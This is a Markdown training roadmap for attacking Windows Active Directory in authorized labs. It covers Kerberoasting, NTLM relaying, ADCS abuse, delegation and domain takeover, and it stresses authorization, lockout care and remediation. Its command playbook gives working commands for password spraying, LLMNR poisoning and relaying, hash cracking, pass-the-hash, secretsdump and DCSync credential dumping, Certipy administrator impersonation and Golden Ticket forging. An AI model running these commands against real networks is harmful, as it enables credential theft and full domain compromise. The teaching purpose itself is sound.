# Active Directory and Windows Attacks Roadmap

Comprehensive enterprise Windows network exploitation covering Active Directory architecture, BloodHound pathing, Kerberos abuse, ADCS escalation, delegation flaws, lateral movement, and domain dominance.

---

## The big picture

Almost every mid-to-large company runs **Active Directory (AD)** to manage employee laptops, servers, printers, and logins in one place. Think of AD as a giant digital phonebook and security guard combined: when you log into your work computer, your laptop checks with a central server—the **Domain Controller (DC)**—to prove who you are and ask what folders or servers you are allowed to touch.

Here is the secret about attacking Active Directory: **you rarely need a software crash or zero-day exploit.** Instead, AD attacks take advantage of how Windows trusts identities and permissions:
- Misconfigured permissions ("Wait, why is the Helpdesk group allowed to reset the Backup Admin's password?")
- Legacy network protocols that broadcast login challenges on the local LAN (**LLMNR/NBT-NS**)
- Weak service account passwords inside Kerberos tickets (**Kerberoasting**)
- Overly permissive certificate templates (**ADCS**)

Understanding how AD connects users, computers, groups, and certificates lets you walk step-by-step from a single low-privilege foothold to full domain compromise—and helps defenders lock down those exact paths.

![Kerberoasting. Any domain user can ask for a ticket to a service. The ticket is locked with the service password, so an attacker can guess that password offline.](../images/kerberoasting.svg)

---

## Before you start

Active Directory builds heavily on Windows internals, networking, and credential formats. Knock out these pillars first:

- [Networking & Protocols](../Foundations/Networking-and-Protocols.md) — DNS, SMB (445), LDAP (389/636), Kerberos (88), WinRM (5985/5986), and subnet routing
- [Linux & Windows Internals](../Foundations/Linux-and-Windows-Internals.md) — Windows Registry, services, PowerShell, NTFS/share permissions, and SAM/LSASS basics
- [Cryptography & PKI](../Foundations/Cryptography-and-PKI.md) — NT hashes vs. Net-NTLMv2, symmetric/asymmetric keys, and X.509 certificates (crucial for Kerberos & ADCS)
- [Privilege Escalation](Privilege-Escalation.md) — Escalating locally on a Windows workstation before pivoting into the domain

---

## The learning path

### Phase 1: AD Architecture, Enumeration, and Initial Foothold

In Phase 1, you learn the vocabulary of Active Directory and how attackers gain their first valid domain account in an authorized internal lab.

- [ ] Map core **AD building blocks**: Forests, Trees, Domains, Organizational Units (OUs), Users, Groups, Computers, Domain Controllers (DCs), `SYSVOL`, and the `NTDS.dit` database
- [ ] Separate **NTLM** (challenge-response `Net-NTLMv1/v2` over the wire vs. stored `NT` hash) from **Kerberos** (`AS-REQ`, `AS-REP`, `TGT`, `TGS-REQ`, `TGS-REP`, `PAC`) and **LDAP/LDAPS**
- [ ] Run unauthenticated and low-privilege enumeration: username validation (`kerbrute`), SMB null sessions/shares, anonymous LDAP queries, Group Policy Preferences (`cpassword`), and careful password spraying (respecting account lockout thresholds!)
- [ ] Understand **LLMNR / NBT-NS / mDNS Poisoning**: capturing `Net-NTLMv2` hashes with `Responder` and relaying NTLM authentication to SMB/LDAP/HTTP targets (`ntlmrelayx.py`) when SMB signing is disabled
- [ ] Collect your first domain map using **BloodHound** (`bloodhound-python` or `SharpHound`) to visualize users, groups, sessions, and ACLs

**Done When:** In a TryHackMe or local AD lab, you can enumerate valid usernames without locking accounts, inspect shares and BloodHound data from a low-privilege user, and explain the difference between cracking a captured `Net-NTLMv2` hash and relaying it.

### Phase 2: Kerberos Attacks, Credential Extraction, and Lateral Movement

In Phase 2, you turn one low-privilege domain account into deeper access by abusing Kerberos tickets, BloodHound ACL paths, and dumped credentials across workstations and servers.

- [ ] Perform **AS-REP Roasting**: find users with `DONT_REQ_PREAUTH` enabled, request their encrypted `AS-REP` material without a password, and crack it offline
- [ ] Perform **Kerberoasting**: request `TGS` service tickets for user accounts that have Service Principal Names (SPNs) (`GetUserSPNs.py`, `Rubeus`) and crack weak service passwords offline
- [ ] Read **BloodHound attack paths** confidently: spot and exploit `WriteDacl`, `GenericAll`, `GenericWrite`, `ForceChangePassword`, `AddMember`, and `WriteOwner` Access Control Entries (ACEs)
- [ ] Dump credentials safely in authorized labs: SAM, LSA Secrets, DPAPI keys, and LSASS memory (`secretsdump.py`, `lsassy`, `Mimikatz`, `nanodump`)
- [ ] Move laterally without plaintext passwords using **Pass-the-Hash (PtH)** (`NT` hashes) and **Pass-the-Ticket (PtT)** (`.ccache` / `.kirbi` Kerberos tickets)
- [ ] Master Windows lateral movement channels: `evil-winrm`, `wmiexec.py`, `smbexec.py`, `psexec.py`, DCOM, and RDP Restricted Admin

**Done When:** You can start with a standard unprivileged domain user in a multi-host AD lab, run BloodHound + Kerberoasting to compromise a mid-tier server admin, dump local/LSASS credentials, and move laterally to a second machine via PtH or PtT.

### Phase 3: ADCS, Delegation Abuse, and Forest Dominance

In Phase 3, you master the enterprise misconfigurations that turn an ordinary server or user into a Domain/Forest Admin even when passwords are strong.

- [ ] Exploit **Kerberos Delegation**:
  - **Unconstrained Delegation:** Coerce a DC or privileged host (`PetitPotam` / `PrinterBug`) to authenticate and capture its `TGT` from memory
  - **Constrained Delegation (`S4U2Self` + `S4U2Proxy`):** Impersonate privileged users to services listed in `msDS-AllowedToDelegateTo`
  - **Resource-Based Constrained Delegation (RBCD):** Write `msDS-AllowedToActOnBehalfOfOtherIdentity` on a target computer object to impersonate a Domain Admin
- [ ] Audit and exploit **Active Directory Certificate Services (ADCS)**: identify `ESC1`–`ESC13` template and CA misconfigurations (SAN spoofing, `WriteDacl` on templates, NTLM relay to `/certsrv/` Web Enrollment `ESC8`) with `Certipy` or `Certify`
- [ ] Chain **ACL & GPO Abuse**: add Shadow Credentials (`msDS-KeyCredentialLink` via `pywhisker`), abuse writable Group Policy Objects (GPOs) to run scheduled tasks/scripts, and understand `AdminSDHolder` persistence
- [ ] Execute **Domain Dominance & Trust Attacks** in lab environments: **DCSync** (`DS-Replication-Get-Changes-All`), Golden Tickets (`krbtgt` AES/NT), Silver Tickets, Diamond/Sapphire Tickets, and cross-forest SID History / Trust key pivots

**Done When:** You can audit an AD lab with `Certipy` and `BloodHound`, exploit at least one delegation or ADCS (`ESC1`/`ESC8`) path to authenticate as a Domain Admin, and run `secretsdump` DCSync to verify domain compromise.

### Phase 4: Hybrid Identity and Attack Path Removal

Modern Windows networks extend into Entra ID, and clients pay for closed attack paths, not for a list of tools.

- [ ] Study **hybrid identity** in a lab: Entra Connect, synced accounts, Primary Refresh Tokens, and how control can move between on-premises and cloud
- [ ] Find **choke points** in BloodHound: the few permissions that, once removed, break most routes to Tier 0
- [ ] Write **fix plans that avoid outages**, including test steps and rollback for certificate templates, delegation, and NTLM limits

**Portfolio Project:** In your own AD lab, document three full attack paths, the logs each one creates, and the fix for each. Include BloodHound graphs from before and after.

**Done When:** After your fixes, the same three paths fail, normal user logins still work, and you can show the detection for each attempt.

---

## Practice

Follow a disciplined internal AD playbook so you don't miss easy wins or trigger lockouts:

1. **Always check password policy first:** Before spraying any password, read `minPwdLength` and `lockoutThreshold` (`netexec smb <DC> --pass-pol`). Never spray if `lockoutThreshold` is low (e.g., 3–5 attempts) without explicit pacing.
2. **Collect BloodHound + SMB signing status early:** Know immediately which hosts have SMB signing disabled (relay targets) and what ACL edges your current user owns.
3. **Inspect every compromised host thoroughly:** Check local SAM, LSASS, DPAPI, browser/KeePass/service creds, and active Kerberos tickets before moving on—credentials are the fuel of AD attacks.
4. **Keep Kerberos clock skew & DNS happy:** Kerberos fails (`KRB_AP_ERR_SKEW`) if your attacker VM clock differs by more than 5 minutes from the DC, and prefers hostnames (`dc01.corp.local`) over raw IPs.

### Practical Command Playbook

```bash
# 1. Check domain password policy & SMB signing status across a lab subnet
netexec smb 10.10.10.0/24 --gen-relay-list relay_targets.txt
netexec smb 10.10.10.10 -u user -p 'Pass123!' --pass-pol

# 2. Safe Kerberos user enumeration & single-password spray
kerbrute userenum -d corp.local --dc 10.10.10.10 users.txt
netexec smb 10.10.10.10 -u users.txt -p 'Spring2025!' --continue-on-success

# 3. LLMNR/NBT-NS Poisoning & NTLM relaying (only where SMB signing = False)
sudo responder -I eth0 -dwPv
impacket-ntlmrelayx -tf relay_targets.txt -smb2support

# 4. BloodHound remote collection
bloodhound-python -u user -p 'Pass123!' -ns 10.10.10.10 -d corp.local -c All

# 5. AS-REP Roasting & Kerberoasting -> crack offline with Hashcat
impacket-GetNPUsers corp.local/ -usersfile users.txt -no-pass -dc-ip 10.10.10.10 -format hashcat -outputfile asrep.hashes
impacket-GetUserSPNs corp.local/user:'Pass123!' -dc-ip 10.10.10.10 -request -outputfile tgs.hashes
hashcat -m 18200 asrep.hashes /usr/share/wordlists/rockyou.txt
hashcat -m 13100 tgs.hashes /usr/share/wordlists/rockyou.txt

# 6. Lateral movement & secrets extraction (Pass-the-Hash / Pass-the-Ticket)
evil-winrm -i 10.10.10.20 -u admin -H <NT_HASH>
impacket-wmiexec corp.local/admin@10.10.10.20 -hashes :<NT_HASH>
impacket-secretsdump corp.local/admin:'Pass123!'@10.10.10.20

impacket-getTGT corp.local/admin -hashes :<NT_HASH>
export KRB5CCNAME=admin.ccache
impacket-psexec -k -no-pass corp.local/admin@dc01.corp.local

# 7. ADCS enumeration & ESC1 exploitation with Certipy
certipy find -u user@corp.local -p 'Pass123!' -dc-ip 10.10.10.10 -vulnerable
certipy req -u user@corp.local -p 'Pass123!' -ca CORP-CA -template VulnTemplate -upn administrator@corp.local
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10

# 8. DCSync & Golden Ticket (lab verification only)
impacket-secretsdump corp.local/dcsync_user:'Pass123!'@dc01.corp.local -just-dc-ntlm
impacket-ticketer -nthash <KRBTGT_NT> -domain-sid <SID> -domain corp.local Administrator
```

### Mapped TryHackMe Labs

#### TryHackMe Active Directory Rooms
- [Attacktive Directory](https://tryhackme.com/room/attacktivedirectory)
- [Post-Exploitation Basics](https://tryhackme.com/room/postexploit)
- [Ustoun](https://tryhackme.com/room/ustoun)
- [Enterprise](https://tryhackme.com/room/enterprise)
- [RazorBlack](https://tryhackme.com/room/raz0rblack)
- [Fusion Corp](https://tryhackme.com/room/fusioncorp)
- [Holo / VulnNet: Roasted](https://tryhackme.com/room/vulnnetroasted)
- [VulnNet: Internal](https://tryhackme.com/room/vulnnetinternal)

#### TryHackMe Windows Rooms
- [Windows Fundamentals 1](https://tryhackme.com/room/windowsfundamentals1xbx), [2](https://tryhackme.com/room/windowsfundamentals2x0x), [3](https://tryhackme.com/room/windowsfundamentals3xzx)
- [Blueprint](https://tryhackme.com/room/blueprint)
- [VulnNet: Active](https://tryhackme.com/room/vulnnetactive)
- [Anthem](https://tryhackme.com/room/anthem)
- [Blue](https://tryhackme.com/room/blue)
- [Relevant](https://tryhackme.com/room/relevant) & [Retro](https://tryhackme.com/room/retro)

---

## Mistakes to avoid

- **Only attack AD environments you built or have explicit written authorization for:** Relaying credentials, dumping `NTDS.dit`, or modifying AD ACLs on a live corporate network without written authorization causes outages and constitutes severe unauthorized access.
- **Never run password spraying before checking the domain lockout policy:** Guessing 5 passwords across 500 users when `lockoutThreshold` is 3 locks out the entire company in ten seconds—causing a real-world Denial of Service.
- **Don't leave Responder or `ntlmrelayx` running unattended on shared networks:** On a real engagement, active poisoning (`-w` WPAD/LLMNR) can break legitimate internal services or intercept traffic out of scope. Test in analyze mode (`-A`) first and confirm scope.
- **Don't modify GPOs, add Domain Admins, or tamper with ADCS templates recklessly:** Never leave backdoor accounts or broken ACLs behind. Document every change (and revert it during cleanup in authorized tests).
- **Don't run `secretsdump` against a massive DC without `-just-dc-user` when testing:** Dumping hundreds of thousands of accounts over a slow tunnel can stall or fill disk space when you only needed `krbtgt` or `Administrator`.

---

## Free tools

- **Core AD & Enumeration Suites:** [Impacket](https://github.com/fortra/impacket), [NetExec](https://github.com/Pennyw0rth/NetExec), [BloodHound](https://github.com/SpecterOps/BloodHound), [ADExplorer](https://learn.microsoft.com/en-us/sysinternals/downloads/adexplorer), [enum4linux-ng](https://github.com/cddmp/enum4linux-ng)
- **Poisoning, Kerberos & ADCS:** [Responder](https://github.com/lgandx/Responder), [Kerbrute](https://github.com/ropnop/kerbrute), [Rubeus](https://github.com/GhostPack/Rubeus), [Certipy](https://github.com/ly4k/Certipy), [pywhisker](https://github.com/ShutdownRepo/pywhisker)
- **Credential & Post-Exploit Toolkits:** [Mimikatz](https://github.com/gentilkiwi/mimikatz), [DSInternals](https://github.com/MichaelGrafnetter/DSInternals), [Ntdsxtract](https://github.com/csababarta/ntdsxtract), [PowerSploit / PowerView](https://github.com/PowerShellMafia/PowerSploit), [AD Attack & Defense](https://github.com/infosecn1nja/AD-Attack-Defense#privilege-escalation)
- **Cheat Sheets:** [Windows & Active Directory Cheat Sheet](https://casvancooten.com/posts/2020/11/windows-active-directory-exploitation-cheat-sheet-and-command-reference/)

---

## What to learn next

- **Master Host Escalation:** Review [Privilege Escalation](Privilege-Escalation.md) for local Windows escalation before AD pivoting.
- **Network Tunneling & Cracking:** Pair AD attacks with [Network Pentesting and Pivoting](Network-Pentesting-and-Pivoting.md) and [Password Cracking and Credential Attacks](Password-Cracking-and-Credential-Attacks.md).
- **Operationalize & Evade:** Advance into [Red Teaming and Evasion](Red-Teaming-and-Evasion.md) for C2 tradecraft, AMSI/ETW concepts, and OPSEC.
- **Validate on Enterprise Labs:** Tackle `Dante`, `Zephyr`, `RastaLabs`, and `Offshore` in the [HackTheBox Roadmap](HackTheBox-Roadmap.md).
- **Cross-Links:** [Offensive Security Index](README.md) · [OSINT Roadmap](../OSINT%20Roadmap/README.md) · [Android Hacking Guide](../Android%20Hacking/README.md) · [TryHackMe Rooms Roadmap](../TryHackMe%20RoadMap/README.md)
